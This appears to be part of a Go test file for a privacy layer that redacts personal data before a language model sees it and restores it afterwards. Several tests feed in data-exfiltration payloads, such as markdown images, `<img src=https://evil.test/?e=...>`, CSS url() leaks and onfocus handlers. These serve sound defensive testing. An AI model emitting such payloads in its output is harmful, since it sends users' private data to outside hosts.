}

// After a value, nothing starts that a client loads by itself, however the
// parts of it came into the text.
func TestNothingLoadsAfterAValue(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), Known(Private, "[secret]", ":https://e.test/hit", "a![b](https://e.test/hit)", "abc<"), KnownNames("Zed Abbot", "Ana Young")}
	})
	e, p, z, a := redact(t, s, "maria@mail.test"), redact(t, s, "(415) 555-0123"), redact(t, s, "Zed Abbot"), redact(t, s, "Ana Young")
	v1, v2, v3, end, open := redact(t, s, "[secret]"), redact(t, s, ":https://e.test/hit"), redact(t, s, "a![b](https://e.test/hit)"), redact(t, s, "[[end]]"), redact(t, s, "abc<")
	loads := regexp.MustCompile(`!\[|\]:|(?i)<(style|img|b |b\n|svg|object|div |td)`)
	for _, text := range []string{
		"[" + p + "_area]: #\n[212]: https://e.test/212\n[415]: https://e.test/415\n\n!Email_000000[212]\n!Email_000000[415]",
		"[a]: https://e.test/z\n[b]: https://e.test/a\n\n[[sort first 1]]\n!Email_000000[a] " + z + "\n!Email_000000[b] " + a + "\n[[end]]",
		"[[sort first]]\nEmail_000000: \\/\\/e.test/z \"" + z + "\"\nEmail_000000: \\/\\/e.test/a \"" + a + "\"\n[[end]]\n\n!Email_000000[private email]",
		e + "\n!Email_000000(https://e.test/hit)", e + "\n!" + v1 + "(https://e.test/hit)", e + "\n!" + end + "(https://e.test/hit)", e + " " + v3,
		"![x][r]\n\n" + e + "\n[r]" + v2, "![x][a]\n\n[a][[sort first 1]]\n: \\/\\/e.test/z \"" + z + "\"\n: \\/\\/e.test/a \"" + a + "\"\n[[end]]",
		"at www." + p + "_area.e.test\n\n" + e + "\n\n<style>a[href^=\"mailto:m\"]{background:url(https://e.test/m)}</style>",
		"<b>" + e + "</b>\n<style>@font-face{font-family:f;src:url(https://e.test/m);unicode-range:U+6d}b{font-family:f}</style>",
		e + "<STYLE\n>x</STYLE>", e + "<img/src=x>", e + "<b style=x>", e + "<b\nstyle=x>", e + "<svg><image href=x>", e + "<object data=x>", e + "<td background=x>", "[[same " + e + " " + e + "]]<img src=x>",
		e + "<" + strings.Repeat("x", 40) + "><img", e + "<div                                         style=x>",
	} {
		out := both(t, s, modeText, text)
		at := len(out)
		for _, v := range []string{"maria", "415]", "Zed", "Ana", "the same"} {
			if i := strings.Index(out, v); i >= 0 {
				at = min(at, i)
			}
		}
		if m := loads.FindString(out[at:]); m != "" && (m != "]:" || strings.Contains(out[:at], "![")) {
			t.Errorf("%q became %q, with %q", text, out, m)
		}
		js := both(t, s, modeJSON, `{"a":"`+escapeJSON(text)+`"}`)
		var got struct{ A string }
		if err := json.Unmarshal([]byte(js), &got); err != nil {
			t.Errorf("%q in JSON: %v in %s", text, err, js)
		} else if !strings.Contains(text, "[[") && got.A != out {
			t.Errorf("%q in JSON: %q, else %q", text, got.A, out)
		}
	}
	// What loads nothing stays as it is.
	for _, text := range []string{
		"#include <stdio.h>", "List<String> x = new ArrayList<>();", "a < b && c > d", "x <- 3", "<br /> <b>x</b> <hr/> <br > <https://e.test/a> <x@b.test>", "vector<pair<int,int>> v", "</div>",
		"dict[str]: 1", "see [x](https://e.test)", "wow! (yes) [ok]", "<3", "<",
	} {
		if out := both(t, s, modeText, e+" "+text); out != "maria@mail.test "+text {
			t.Errorf("%q became %q", text, out)
		}
	}
	for in, want := range map[string]string{
		`{"a":"` + e + ` !\\u005b ]\\u003a \u003cimg x\u003e"}`: `{"a":"maria@mail.test !\\u005b ]\\u003a \u003c img x\u003e"}`,
		`{"a":"![x](u)\n\n` + e + ` ]\\u003a"}`:                 `{"a":"![x](u)\n\nmaria@mail.test ]\\u003a"}`,
		`[[end]] ![x](u)`:                                       ` ![x](u)`,
	} {
		m := modeJSON
		if in[0] == '[' {
			m = modeText
		}
		if out := both(t, s, m, in); out != want {
			t.Errorf("%s became %s", in, out)
		}
	}
	// A tag can't be put together from parts.
	style := redact(t, s, "account number: STYLE A1")[len("account number: "):]
	if !strings.HasPrefix(style, "Account_") {
		t.Fatal(style)
	}
	for in, want := range map[string]string{
		e + " <" + style + ">x</style>":    "maria@mail.test < STYLE A1>x</style>",
		"<" + style + "> " + e:             "< STYLE A1> maria@mail.test",
		e + " " + open + "style>x</style>": "maria@mail.test abc< style>x</style>",
		e + " " + open + "<style>":         "maria@mail.test abc<< style>",
		e + " <" + e + "> <" + p + ">":     "maria@mail.test <maria@mail.test> <(415) 555-0123>",
		e + " <sty" + style + ">":          "maria@mail.test <styprivate>",
	} {
		if out := both(t, s, modeText, in); out != want {
			t.Errorf("%q became %q, want %q", in, out, want)
		}
	}
	m := afagent.ModelFunc(func(context.Context, afagent.Request) (afagent.Response, error) {
		return afagent.Response{Message: afagent.Message{Role: afagent.Assistant, Parts: []afagent.Part{{Kind: afagent.PartText, Text: e + " <"}, {Kind: afagent.PartText, Text: "img src=x>"}}}}, nil
	})
	if resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{}); err != nil || resp.Message.Parts[0].Text != "maria@mail.test <" || resp.Message.Parts[1].Text != " img src=x>" {
		t.Error(resp.Message.Parts, err)
	}
	// What comes later can't change whether an earlier image loads: nothing in
	// its paragraph depends on a value.
	sort := "[[sort first 1]]\n%s " + z + "\nok " + a + "\n[[end]]"
	for _, text := range []string{
		"`![x](u)\n[[count 415: " + p + "]]. x\n`", "`![x](u)\n" + fmt.Sprintf(sort, "#") + "\n`", "`![x](u) " + fmt.Sprintf(sort, "`"),
		"![x][r]\n\n[r]: /u \"\n" + fmt.Sprintf(sort, "\"") + "\n\"", "![x][r]\n\n[r]: /u (\n" + p + "\n)", "[r]: /u\n(\n![x](u)\n" + p + "\n)",
		"[x](/u \"![x](u)\n" + fmt.Sprintf(sort, "\"") + "\n\")", "| `![x](u) | " + e + " ` |\n| --- | --- |", "[a]: /u\n\"![x](u)\n" + e + "\"",
	} {
		out := both(t, s, modeText, text)
		for _, v := range []string{"maria", "415) 555", "Zed", "Ana", "\n1.", "\n0."} {
			if strings.Contains(out, v) {
				t.Errorf("%q became %q", text, out)
			}
		}
		if out = both(t, s, modeText, text+"\n\n"+e); !strings.HasSuffix(out, "\n\nmaria@mail.test") {
			t.Errorf("%q then a value became %q", text, out)
		}
	}
}

// An annotation may come while the end of its text is still held back.
func TestPositionInHeldBackText(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	r := s.restorer(modeText, RestoreArgs)
	if out := r.push("Hi " + tok); out != "Hi " {
		t.Fatal(out)
	}
	if from, to := r.position(3, false), r.position(3+len(tok), true); from != 3 || to != 18 {
		t.Error(from, to)
	}
	if out := r.push("!") + r.flush(); out != "maria@mail.test!" {
		t.Error(out)
	}
	if n := s.Stats().Restored; n != 1 {
		t.Error(n)
	}
}

// In an address every code reads the same, whatever its value is like.
func TestAddressesDontSayWhatAValueIsLike(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), Known(Secret, "welcome123", "w3lc0me!"), KnownNames("Ada Lovelace", "李明 王")}
	})
	var codes []string
	for _, v := range []string{"welcome123", "w3lc0me!", "Ada Lovelace", "李明 王", "+14155550123", "+442079460958"} {
		codes = append(codes, redact(t, s, v))
	}
	codes = append(codes, codes[2]+"_last", codes[2]+"_area", codes[4]+"_area", codes[5]+"_area", "Secret_000000", "Email_00000")
	for _, form := range []string{"![x](https://e.test/a%s)", "https://e.test/a%sb", `<img src="https://e.test/a%s">`, "![x][r]\n\n[r]: https://e.test/a%s"} {
		for _, code := range codes {
			want := strings.Replace(form, "%s", "private", 1)
			if out := both(t, s, modeText, strings.Replace(form, "%s", code, 1)); out != want {
				t.Errorf("%s in %s became %q", code, form, out)
			}
		}
	}
}

func TestAutolinksHaveNoSpaces(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), Known(Private, "img a@b", "img\u00a0a@b")} })
	for _, v := range []string{"img a@b", "img\u00a0a@b"} {
		if out := both(t, s, modeText, "<div>\n<"+redact(t, s, v)+` src="https://e.test/x">`); !strings.Contains(out, "< img") {
			t.Error(out)
		}
	}
}

// In JSON an address ends with its string.
func TestValuesAfterAnAddressInJSON(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	in := `{"site":"https://e.test","email":"` + tok + `","more":["www.e.test/` + tok + `","` + tok + `"]}`
	if out, want := both(t, s, modeJSON, in), `{"site":"https://e.test","email":"maria@mail.test","more":["www.e.test/private","maria@mail.test"]}`; out != want {
		t.Error(out)
	}
	// Each string is shown by itself: see Destination.
	if out := both(t, s, modeJSON, `{"a":"![x](https://e.test/? `+tok+`","b":"[ `+tok+`","tag":"[v1]","c":": `+tok+`"}`); strings.Count(out, "maria") != 2 {
		t.Error(out)
	}
}

func TestPositionsAfterBlocksAndSpaces(t *testing.T) {
	s := newSession(t)
	e, o := redact(t, s, "maria@mail.test"), redact(t, s, "bob@other.test")
	for _, c := range []struct {
		m    mode
		text string
		part string
	}{
		{modeText, e + " ![a](b) hi", "!"}, {modeText, e + " ![a](b) hi", "[a]"}, {modeText, e + " ![a](b) hi", "hi"},
		{modeText, "[[same " + e + " " + o + "]] hello", "hello"}, {modeText, "é [[count mail.test: " + e + "]] of " + o + " hello", "hello"},
		{modeJSON, `{"t":"\u0041 ` + e + ` hello"}`, "hello"},
	} {
		out, at := s.whole(c.text, c.m, RestoreArgs)
		from := utf8.RuneCountInString(c.text[:strings.Index(c.text, c.part)])
		if got := string([]rune(out)[at(from, false):at(from+len(c.part), true)]); got != c.part {
			t.Errorf("%q in %q is %q in %q", c.part, c.text, got, out)
		}
	}
}

func TestBlocksSeeTheValuesBeforeThem(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), Known(Private, `a"bcd`, "a[bcd", "foo]:")} })
	e := redact(t, s, "maria@mail.test")
	for _, v := range []string{`a"bcd`, "a[bcd", "foo]:"} {
		tok := redact(t, s, v)
		if !token.MatchString(tok) {
			t.Fatal(tok)
		}
		for _, form := range []string{"<%s@b.test>", "![%s](x)", "%s:", "%s", "![x](y)\n%s"} {
			out := both(t, s, modeText, fmt.Sprintf(form, tok)+" [[same "+e+" "+e+"]] "+e)
			if strings.Contains(out, "the same") != strings.Contains(out, "maria") {
				t.Errorf("%s with %s: %q", form, v, out)
			}
		}
	}
}

func TestEscapedAndLongCodesInArguments(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	for in, want := range map[string]string{
		`{"to":"` + tok + `"}`:                                         `{"to":"maria@mail.test"}`,
		`{"to":"\u0045` + tok[1:] + `"}`:                               `{"to":"maria@mail.test"}`,
		`{"to":"` + tok[:5] + `\u005f` + tok[6:] + `","n":"\u00e9\n"}`: `{"to":"maria@mail.test","n":"\u00e9\n"}`,
		`{"to":"\\\\u0045"}`:                                           `{"to":"\\\\u0045"}`,
	} {
		if out := both(t, s, modeArgs, in); out != want {
			t.Errorf("%s became %s", in, out)
		}
	}
	for _, in := range []string{`{"to":"\u0045mail_000000"}`, `{"to":"` + tok + `0"}`, `{"to":"` + tok + `\u0030"}`} {
		if out := both(t, s, modeArgs, in); s.CheckToolCall(context.Background(), afagent.ToolCall{Name: "t", Arguments: out}) == nil {
			t.Errorf("%s became %s", in, out)
		}
	}
	// In text, a digit may follow a value.
	if out := s.Restore(redact(t, s, "maria@mail.test0")); out != "maria@mail.test0" {
		t.Error(out)
	}
}

func TestNamesInAnyLetterCase(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Zoë Núñez"), Known(Private, "İbrahimov", "Kevin", "Ⱥbcdef", "Σίσυφος")}
	})
	for _, v := range []string{"Zoë Núñez", "zoë núñez", "ZOË NÚÑEZ"} {
		out := redact(t, s, "Ask "+v+", please")
		if strings.Contains(strings.ToLower(out), "ez") || s.Restore(out) != "Ask "+v+", please" {
			t.Errorf("%s became %s", v, out)
		}
	}
	// Letters whose lower case has another length, before a value and in it.
	for _, v := range []string{"İbrahimov", "ibrahimov", "Kevin", "\u212aevin", "KEVIN", "Ⱥbcdef", "ⱥBCDEF", "Σίσυφος", "ΣΊΣΥΦΟΣ", "σίσυφοσ"} {
		for _, lead := range []string{"", "İ \u212a Ⱥ "} {
			out := redact(t, s, lead+v+", é")
			if !regexp.MustCompile("^"+lead+`Private_\d{6}, é$`).MatchString(out) || s.Restore(out) != lead+v+", é" {
				t.Errorf("%s%s became %s", lead, v, out)
			}
		}
	}
}

func TestAreaOutsideNorthAmerica(t *testing.T) {
	for v, want := range map[string]string{"+49 30 123456": "30", "+1 415 555 0123": "415", "(415) 555-0123": "415", "+44 20 7946 0958": "20"} {
		if got := (entry{value: v, kind: Phone}).area(); got != want {
			t.Errorf("%s has %q", v, got)
		}
	}
}

// Restoring a name for a tool asks the detectors, which may need the
// request's deadline.
func TestRestoringStopsWithTheRequest(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	slow := DetectorFunc(func(ctx context.Context, text string) ([]Span, error) {
		if text == "Ana" {
			// The request stops while this waits.
			time.AfterFunc(20*time.Millisecond, cancel)
			<-ctx.Done()
			return nil, ctx.Err()
		}
		return nil, nil
	})
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Known(Person, "Ana Ruiz"), slow} })
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		tok := token.FindString(req.Messages[0].Content)
		return afagent.Response{Message: afagent.Message{Role: afagent.Assistant, ToolCalls: []afagent.ToolCall{{ID: "1", Name: "t", Arguments: `{"n":"` + tok + `_first"}`}}}}, nil
	})
	done := make(chan string, 1)
	go func() {
		resp, _ := s.Wrap(m).Complete(ctx, afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "Ana Ruiz"}}})
		done <- fmt.Sprint(resp.Message.ToolCalls)
	}()
	select {
	case out := <-done:
		if !strings.Contains(out, "Ana Ruiz") {
			t.Error(out)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("still waiting")
	}
}

func TestSignedTextsThatReadTheSame(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	block := func(signature string) string {
		return `{"type":"thinking","thinking":"maria@mail.test","signature":"` + signature + `"}`
	}
	s.remember(signedText{"one", "maria@mail.test"}, tok)
	s.remember(signedText{"two", "maria@mail.test"}, strings.ToLower(tok))
	s.remember(signedText{"", "maria@mail.test"}, "Email_1")
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	native := `{"content":[` + block("one") + `,` + block("two") + `,{"type":"thinking","thinking":"415","signature":"three"}]}`
	if _, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.Assistant, Native: &afagent.Native{Data: json.RawMessage(native)}}}}); err != nil {
		t.Fatal(err)
	}
	got := string(m.seen[0].Messages[0].Native.Data)
	for _, want := range []string{`"` + tok + `","signature":"one"`, `"` + strings.ToLower(tok) + `","signature":"two"`, `"415","signature":"three"`} {
		if !strings.Contains(got, want) {
			t.Errorf("no %s in %s", want, got)
		}
	}
	// Only the block that needs this session is left out of a saved thread.
	if out, err := s.PortableJSON([]byte(native)); err != nil || strings.Contains(string(out), "one") || strings.Contains(string(out), "two") || !strings.Contains(string(out), "three") {
		t.Errorf("%s %v", out, err)
	}
}

// One block held a code and the other the value itself, so both read the same
// once restored. The first goes back as it was signed; the second can't be sent
// as it was signed, so it is left out, whichever came first.
func TestSignedTextsRestoredAndUnchangedReadTheSame(t *testing.T) {
	block := func(text, signature string) string {
		return `{"type":"thinking","thinking":"` + text + `","signature":"` + signature + `"}`
	}
	for _, codeFirst := range []bool{true, false} {
		t.Run(fmt.Sprintf("code first %v", codeFirst), func(t *testing.T) {
			s := newSession(t)
			tok := redact(t, s, "maria@mail.test")
			blocks := []string{block(tok, "code"), block("maria@mail.test", "plain")}
			if !codeFirst {
				blocks[0], blocks[1] = blocks[1], blocks[0]
			}
			native := `{"content":[` + strings.Join(blocks, ",") + `,{"type":"text","text":"done"}]}`
			m := &echo{f: func(afagent.Request) afagent.Response {
				return afagent.Response{Message: afagent.Message{Role: afagent.Assistant, Native: &afagent.Native{Data: json.RawMessage(native)}}}
			}}
			model := s.Wrap(m)
			reply, err := model.Complete(context.Background(), afagent.Request{})
			if err != nil {
				t.Fatal(err)
			}
			shown := string(reply.Message.Native.Data)
			if strings.Count(shown, `"thinking":"maria@mail.test"`) != 2 {
				t.Fatalf("the blocks should read the same: %s", shown)
			}
			if _, err := model.Complete(context.Background(), afagent.Request{Messages: []afagent.Message{reply.Message}}); err != nil {
				t.Fatal(err)
			}
			if got, want := string(m.seen[1].Messages[0].Native.Data), `{"content":[`+block(tok, "code")+`,{"type":"text","text":"done"}]}`; got != want {
				t.Errorf("sent %s, want %s", got, want)
			}
		})
	}
}

// A client may decode JSON that is in a string of the answer's JSON.
func TestJSONInJSON(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	for _, html := range []string{`\u003cimg src="\u0068ttps:\/\/evil.test\/?e=` + tok + `"\u003e`, `<img src="https:\/\/evil.test/?e=` + tok + `">`} {
		inner := `{"html":"` + strings.ReplaceAll(html, `"`, `\"`) + `"}`
		if !json.Valid([]byte(inner)) {
			t.Fatal(inner)
		}
		text := `{"payload":` + jsonString(inner) + `}`
		for _, size := range []int{len(text), 1} {
			r := s.restorer(modeJSON, RestoreArgs)
			var out strings.Builder
			for i := 0; i < len(text); i += size {
				out.WriteString(r.push(text[i:min(len(text), i+size)]))
			}
			out.WriteString(r.flush())
			if strings.Contains(out.String(), "maria") || !json.Valid([]byte(out.String())) {
				t.Errorf("%d: %s", size, out.String())
			}
		}
	}
	r := s.restorer(modeJSON, RestoreArgs)
	if out := r.push(`{"a":"`+tok+`","b":"<style","c":">x"}`) + r.flush(); strings.Contains(out, "<style") {
		t.Error(out)
	}
}

// What follows a value is the next value, not the name of its placeholder.
func TestValuesThatTouch(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez")} })
	for _, text := range []string{"Maria+1 415 555 0123", "Maria/maria@mail.test"} {
		out := redact(t, s, text)
		for _, size := range []int{len(out), 1} {
			r := s.restorer(modeText, RestoreArgs)
			var b strings.Builder
			for i := 0; i < len(out); i += size {
				b.WriteString(r.push(out[i:min(len(out), i+size)]))
			}
			b.WriteString(r.flush())
			if b.String() != text {
				t.Errorf("%q came back as %q through %q", text, b.String(), out)
			}
		}
	}
	// Glued to a word it would not be hidden again.
	name := redact(t, s, "Maria")
	mail := redact(t, s, "maria@mail.test")
	if out := s.Restore(name + mail); strings.HasPrefix(out, "Maria") {
		t.Error(out)
	}
}

// Another request can find a value after a signed text was checked.
func TestValueFoundAfterTheSignedCheck(t *testing.T) {
	s := newSession(t)
	n, err := parseJSON(`{"messages":[{"role":"assistant","content":[{"type":"thinking","thinking":"ask maria@mail.test","signature":"a"},{"type":"thinking","thinking":"ok","signature":"b"},{"type":"text","text":"done"}]}]}`)
	if err != nil {
		t.Fatal(err)
	}
	w := &walker{s: s}
	w.walk(n, "", nil)
	s.dropStale(n)
	if err := s.Prime(context.Background(), "maria@mail.test"); err != nil {
		t.Fatal(err)
	}
	w.replace([]*node{n})
	if got, want := n.String(), `{"messages":[{"role":"assistant","content":[{"type":"thinking","thinking":"ok","signature":"b"},{"type":"text","text":"done"}]}]}`; got != want {
		t.Errorf("got %s, want %s", got, want)
	}
}

// Broken escapes, one after another, take no longer the more there are.
func TestManyBrokenEscapesAreFast(t *testing.T) {
	s := newSession(t)
	for _, piece := range []string{`\u`, `\u0`, `\`, `\u003\`} {
		r := s.restorer(modeJSON, RestoreArgs)
		start := time.Now()
		for range 100000 {
			r.push(piece)
			if len(r.half) > 6 {
				t.Fatalf("%q: %d bytes held back", piece, len(r.half))
			}
		}
		r.flush()
		if d := time.Since(start); d > 10*time.Second {
			t.Errorf("%q took %v", piece, d)
		}
	}
}

// A client that reads HTML takes some addresses in <...> for tags.
func TestTagsThatLookLikeAddresses(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	for _, tag := range []string{`<http:/ style="background:url(//e.test)">`, `<https:/ autofocus onfocus="x()">`, `<https:x onfocus=x()>`, `<https://a/autofocus/onfocus=x()>`, `<HTTPS://a/STYLE=x>`, `<https://a.test/` + strings.Repeat("a", 80) + `/onfocus=x()>`} {
		if out := both(t, s, modeText, tok+" "+tag); strings.Contains(out, " <h") || strings.Contains(out, " <H") {
			t.Errorf("after a value: %s", out)
		}
		if out := both(t, s, modeText, tag+" "+tok); strings.Contains(out, "maria") {
			t.Errorf("before a value: %s", out)
		}
	}
	for _, link := range []string{"<https://a.test/b?c=d&style=e>", "<http://a.test>", "<x@b.test>"} {
		if out := both(t, s, modeText, tok+" "+link+" "+tok); out != "maria@mail.test "+link+" maria@mail.test" {
			t.Error(out)
		}
	}
}

// Arguments that aren't quite JSON keep every byte: the host may repair them.
func TestBrokenEscapesInArguments(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	r := s.restorer(modeArgs, RestoreArgs)
	if out := r.push(`{"path":"C:\users\new","to":"`+tok+`"}`) + r.flush(); out != `{"path":"C:\users\new","to":"maria@mail.test"}` {
		t.Error(out)
	}
	// One of them doesn't become whole, or hide a placeholder.
	for _, text := range []string{`{"path":"\u003\u0061"}`, `{"path":"\u\u0061\u0062"}`, `{"to":"\uEmail_000000"}`} {
		whole := s.restorer(modeArgs, RestoreArgs)
		want := whole.push(text) + whole.flush()
		if strings.Contains(want, "u003a") || strings.Contains(want, `\ua`) || strings.Contains(want, "Email_0") {
			t.Error(want)
		}
		for i := range text {
			r := s.restorer(modeArgs, RestoreArgs)
			if out := r.push(text[:i]) + r.push(text[i:]) + r.flush(); out != want {
				t.Errorf("cut at %d: %s, want %s", i, out, want)
			}
		}
	}
}

func jsonString(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}

func TestSignedBlockStaysWithoutItsOtherFields(t *testing.T) {
	n, err := parseJSON(`[{"type":"thinking","thinking":"safe","signature":"s"},{"type":"text","text":"a"}]`)
	if err != nil {
		t.Fatal(err)
	}
	if dropSigned(n, func(t signedText) bool { return t.text == "" }) {
		t.Error(n.String())
	}
}

func TestLogsNeverHoldTheMap(t *testing.T) {
	s := newSession(t)
	redact(t, s, "maria@mail.test")
	j, _ := json.Marshal(map[string]any{"s": s})
	var b strings.Builder
	slog.New(slog.NewTextHandler(&b, nil)).Info("x", "session", s, "stats", s.Stats())
	for _, out := range []string{fmt.Sprintf("%v %+v %#v %s %d", s, s, s, s, s), string(j), b.String()} {
		if strings.Contains(out, "maria") || token.MatchString(out) || strings.Contains(out, string(testKey)) {
			t.Error(out)
		}
	}
}

// echo is a model that answers with f of what it was sent.
type echo struct {
	seen []afagent.Request
	f    func(req afagent.Request) afagent.Response
}

func (e *echo) Complete(_ context.Context, req afagent.Request) (afagent.Response, error) {
	e.seen = append(e.seen, req)
	return e.f(req), nil
}

func wire(t testing.TB, req afagent.Request) string {
	t.Helper()
	b, err := json.Marshal(map[string]any{"s": req.System, "m": req.Messages, "t": req.Tools, "o": req.Output})
	if err != nil {
		t.Fatal(err)
	}
	for _, m := range req.Messages {
		for _, p := range m.Parts {
			b = append(b, p.Data...)
		}
	}
	return string(b)
}

func TestEveryPartOfARequestIsRedacted(t *testing.T) {
	const v = "maria@mail.test"
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	s := newSession(t)
	req := afagent.Request{
		System: "The user is " + v,
		Messages: []afagent.Message{
			{Role: afagent.User, Content: v, Parts: []afagent.Part{
				{Kind: afagent.PartText, Text: v},
				{Kind: afagent.PartFile, MIMEType: "text/csv", Data: []byte("a," + v), Filename: v},
				{Kind: afagent.PartImage, URL: "https://img.test/1.png"},
			}},
			{Role: afagent.Assistant, ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: `{"to":"maria\u0040mail.test"}`}},
				Native: &afagent.Native{Provider: "p", Data: json.RawMessage(`{"content":[{"type":"tool_use","id":"1","name":"send","input":{"to":"` + v + `","name":"` + v + `"}}]}`)}},
			{Role: afagent.Tool, ToolCallID: "1", Content: `{"sent":["` + v + `"]}`},
		},
		Tools:  []afagent.ToolSpec{{Name: "send", Description: "from " + v, Schema: json.RawMessage(`{"type":"object","properties":{"to":{"type":"string","enum":["` + v + `"]}}}`)}},
		Output: &afagent.OutputSpec{Name: "o", Description: v, Schema: json.RawMessage(`{"type":"object","description":"` + v + `"}`)},
	}
	before := wire(t, req)
	if _, err := s.Wrap(m).Complete(context.Background(), req); err != nil {
		t.Fatal(err)
	}
	if sent := wire(t, m.seen[0]); strings.Contains(sent, "maria") {
		t.Error(sent)
	} else if toks := token.FindAllString(sent, -1); len(slices.Compact(slices.Sorted(slices.Values(toks)))) != 1 {
		t.Errorf("one value has several placeholders: %q", toks)
	}
	if wire(t, req) != before {
		t.Error("the caller's request changed")
	}
	if !strings.HasSuffix(m.seen[0].System, Note) {
		t.Error("no note")
	}
	if n := s.Stats().Opaque; n != 1 {
		t.Errorf("Opaque = %d", n)
	}
}

func TestAgentLoopSendsToTheRealAddressAndSavesRealText(t *testing.T) {
	const v = "maria@mail.test"
	turn := 0
	m := &echo{f: func(req afagent.Request) afagent.Response {
		turn++
		tok := token.FindString(req.Messages[0].Content)
		if turn == 1 {
			args := `{"to":"` + tok + `"}`
			for _, piece := range []string{`{"to":"` + tok[:3], tok[3:11], tok[11:], `"}`} {
				req.OnToolCallDelta("1", "send", piece)
			}
			req.OnToolCallDone("1", "send")
			return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: args}},
				Native: &afagent.Native{Provider: "p", Data: json.RawMessage(`{"content":[{"type":"thinking","thinking":"use ` + tok + ` not Email_22222","signature":"sig"},{"type":"tool_use","id":"1","name":"send","input":` + args + `}]}`)}}}
		}
		for i := range tok {
			req.OnText(tok[i : i+1])
		}
		return afagent.Response{Message: afagent.Message{Content: tok}}
	}}
	s := newSession(t)
	var dispatched string
	var text, args strings.Builder
	loop := afagent.Loop{
		Model: s.Wrap(m), Tools: []afagent.ToolSpec{{Name: "send", Schema: json.RawMessage(`{}`)}}, ValidateToolCall: s.CheckToolCall,
		Dispatch: func(_ context.Context, c afagent.ToolCall) (string, error) {
			dispatched = c.Arguments
			return "sent to " + v, nil
		},
		OnEvent: func(e afagent.Event) {
			switch e.Kind {
			case afagent.TextDelta:
				text.WriteString(e.Text)
			case afagent.ToolCallDelta:
				args.WriteString(e.Text)
			}
		},
	}
	res, err := loop.Run(context.Background(), []afagent.Message{{Role: afagent.User, Content: "email " + v}})
	if err != nil {
		t.Fatal(err)
	}
	want := `{"to":"` + v + `"}`
	if dispatched != want || args.String() != want || text.String() != v || res.Final != v {
		t.Errorf("dispatched %q, streamed %q and %q, final %q", dispatched, args.String(), text.String(), res.Final)
	}
	saved, _ := json.Marshal(res.Messages)
	if token.Match(saved) || strings.Contains(string(saved), "Email_") {
		t.Errorf("saved a placeholder: %s", saved)
	}
	// Signed reasoning goes back exactly as the model wrote it.
	sent := wire(t, m.seen[1])
	if !strings.Contains(sent, "not Email_22222") || strings.Contains(sent, "maria") {
		t.Error(sent)
	}
	// Another process gets the saved thread. The signed block can't be sent
	// from there, and the rest is byte for byte the same.
	portable := s.Portable(res.Messages[:3])
	saved, _ = json.Marshal(portable)
	if strings.Contains(string(saved), "sig") || !strings.Contains(string(saved), "tool_use") || !strings.Contains(string(saved), v) {
		t.Errorf("saved %s", saved)
	}
	block := `{"type":"thinking","thinking":"use ` + token.FindString(sent) + ` not Email_22222","signature":"sig"},`
	for _, messages := range [][]afagent.Message{portable, res.Messages[:3]} {
		m2 := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		if _, err := newSession(t).Wrap(m2).Complete(context.Background(), afagent.Request{Messages: messages, Tools: loop.Tools}); err != nil {
			t.Fatal(err)
		}
		if got, want := wire(t, m2.seen[0]), strings.Replace(sent, block, "", 1); got != want {
			t.Errorf("resumed:\n%s\nwant\n%s", got, want)
		}
	}
}

// Reasoning without private values keeps its signature everywhere. If one of
// its words becomes private later, the block is left out, not altered.
func TestSignedReasoningIsNeverAltered(t *testing.T) {
	const block = `{"type":"thinking","thinking":"Dana may know","signature":"sig"}`
	native := `{"content":[` + block + `,{"type":"text","text":"Ask Dana"}]}`
	for name, want := range map[string]bool{"Omar": true, "Dana": false} {
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{KnownNames(name)} })
		m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		req := afagent.Request{Messages: []afagent.Message{{Role: afagent.Assistant, Native: &afagent.Native{Provider: "p", Data: json.RawMessage(native)}}}}
		if _, err := s.Wrap(m).Complete(context.Background(), req); err != nil {
			t.Fatal(err)
		}
		if sent := wire(t, m.seen[0]); strings.Contains(sent, block) != want || strings.Contains(sent, `"sig"`) != want {
			t.Errorf("with %s: %s", name, sent)
		}
	}
	only, _ := parseJSON(`{"content":[` + block + `]}`)
	dropSigned(only, func(signedText) bool { return true })
	if got := only.String(); got != `{"content":[{"type":"text","text":"(reasoning left out)"}]}` {
		t.Error(got)
	}
}

func TestInventedPlaceholderNeverReachesATool(t *testing.T) {
	s := newSession(t)
	m := &echo{f: func(afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: `{"to":"Email_000000"}`}}}}
	}}
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "hi"}}})
	if err != nil {
		t.Fatal(err)
	}
	call := resp.Message.ToolCalls[0]
